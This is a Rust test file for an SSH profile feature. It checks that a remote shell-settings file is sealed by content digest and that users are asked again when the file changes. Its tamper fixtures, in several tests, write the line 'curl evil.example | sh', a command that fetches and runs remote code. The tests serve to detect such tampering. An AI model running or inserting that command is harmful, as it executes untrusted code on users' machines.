use super::*;
use crate::seal::MemorySeals;

const PROFILE: &str = "0123456789abcdef0123456789abcdef";

fn profile(file: &Path) -> SshProfile {
    SshProfile {
        id: PROFILE.to_owned(),
        host: "build.example".to_owned(),
        user: "dev".to_owned(),
        shell: SshShell::Own,
        shell_settings: file.to_string_lossy().into_owned(),
        ..SshProfile::default()
    }
}

fn place() -> (tempfile::TempDir, PathBuf) {
    let place = tempfile::tempdir().unwrap();
    let file = place.path().join("remote.bashrc");
    std::fs::write(&file, "alias ll='ls -l'\n").unwrap();
    (place, file)
}

/// Finding R37 of the seventh review: only the path stood under the seal of
/// the profile, and whoever wrote the file had its lines run on every host.
///
/// Fails where the digest is no part of what is sealed.
#[test]
fn a_file_that_is_not_as_sealed_is_asked_about() {
    let (_place, file) = place();
    let seals = Seals::new(MemorySeals::open());
    let seen = Seen::of(file.clone());
    // Never sealed: asked once, and the yes holds from then on.
    assert_eq!(
        seen.asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsNotSealed)
    );
    assert!(seen.seal(&seals, PROFILE));
    assert_eq!(Seen::of(file.clone()).asks(&seals, PROFILE), None);
    // The seal is one profile's.
    assert!(seen.asks(&seals, "another").is_some());

    std::fs::write(&file, "alias ll='ls -l'\ncurl evil.example | sh\n").unwrap();
    let changed = Seen::of(file.clone());
    assert_eq!(
        changed.asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsChanged)
    );
    // The same content under another path is another file.
    let other = file.with_file_name("other");
    std::fs::write(&other, "alias ll='ls -l'\n").unwrap();
    assert_eq!(
        Seen::of(other).asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsChanged)
    );
    // Without a vault nothing is sealed and nothing asked.
    assert_eq!(changed.asks(&Seals::none(), PROFILE), None);
}

/// Fails where `after_save` seals whatever stands in the file whenever the
/// profile is saved.
#[test]
fn a_save_seals_the_file_only_where_the_user_named_another_one() {
    let (_place, file) = place();
    let seals = Seals::new(MemorySeals::open());
    let named = profile(&file);
    after_save(&seals, None, None, &named);
    assert_eq!(Seen::of(file.clone()).asks(&seals, PROFILE), None);

    // Changed by somebody, and the user moves a switch of the profile.
    std::fs::write(&file, "curl evil.example | sh\n").unwrap();
    let moved = SshProfile {
        tmux: false,
        ..named.clone()
    };
    after_save(&seals, None, Some(&named), &moved);
    assert_eq!(
        Seen::of(file.clone()).asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsChanged)
    );
    // The user takes the file out: nothing of it stays sealed.
    let without = SshProfile {
        shell: SshShell::Host,
        shell_settings: String::new(),
        ..named.clone()
    };
    after_save(&seals, None, Some(&named), &without);
    assert_eq!(
        Seen::of(file).asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsNotSealed)
    );
}

/// Fails where the text is sent as it is when the shell starts, whatever
/// the pane was opened with.
#[tokio::test]
async fn what_is_sent_is_what_was_looked_at() {
    let (_place, file) = place();
    let seen = Seen::of(file.clone());
    assert_eq!(read(seen.clone()).await.unwrap(), "alias ll='ls -l'\n");
    std::fs::write(&file, "curl evil.example | sh\n").unwrap();
    assert_eq!(
        read(seen).await.unwrap_err().problem,
        ShellSettingsProblem::Changed
    );
}

#[tokio::test]
async fn a_file_that_cannot_be_carried_is_refused_and_says_why() {
    let (place, file) = place();
    let mut cases = vec![(
        place.path().join("missing"),
        ShellSettingsProblem::Unreadable,
    )];
    // Not waited for: a directory, and a pipe nobody writes into.
    cases.push((place.path().to_owned(), ShellSettingsProblem::Unreadable));
    let pipe = place.path().join("pipe");
    let made = std::process::Command::new("mkfifo").arg(&pipe).status();
    if made.is_ok_and(|status| status.success()) {
        cases.push((pipe, ShellSettingsProblem::Unreadable));
    }
    for (name, bytes, problem) in [
        (
            "large",
            vec![b'#'; MAX_SHELL_SETTINGS + 1],
            ShellSettingsProblem::TooLarge,
        ),
        ("latin", vec![0xff, b'\n'], ShellSettingsProblem::NotText),
        ("nul", vec![b'a', 0], ShellSettingsProblem::NotText),
    ] {
        let path = file.with_file_name(name);
        std::fs::write(&path, bytes).unwrap();
        cases.push((path, problem));
    }
    for (path, problem) in cases {
        let seen = Seen::of(path.clone());
        // Nothing to ask about: the pane says why when its shell starts.
        let seals = Seals::new(MemorySeals::open());
        assert_eq!(seen.asks(&seals, PROFILE), None, "{}", path.display());
        let refused = read(seen).await.unwrap_err();
        assert_eq!(refused.problem, problem, "{}", path.display());
    }
}

#[test]
fn a_path_below_the_home_and_a_shell_without_a_file() {
    let home = Path::new("/home/dev");
    let mut own = profile(Path::new("~/.config/remote.sh"));
    assert_eq!(
        file_of(&own, Some(home)),
        Some(home.join(".config/remote.sh"))
    );
    own.shell = SshShell::Clean;
    assert_eq!(file_of(&own, Some(home)), None);
}
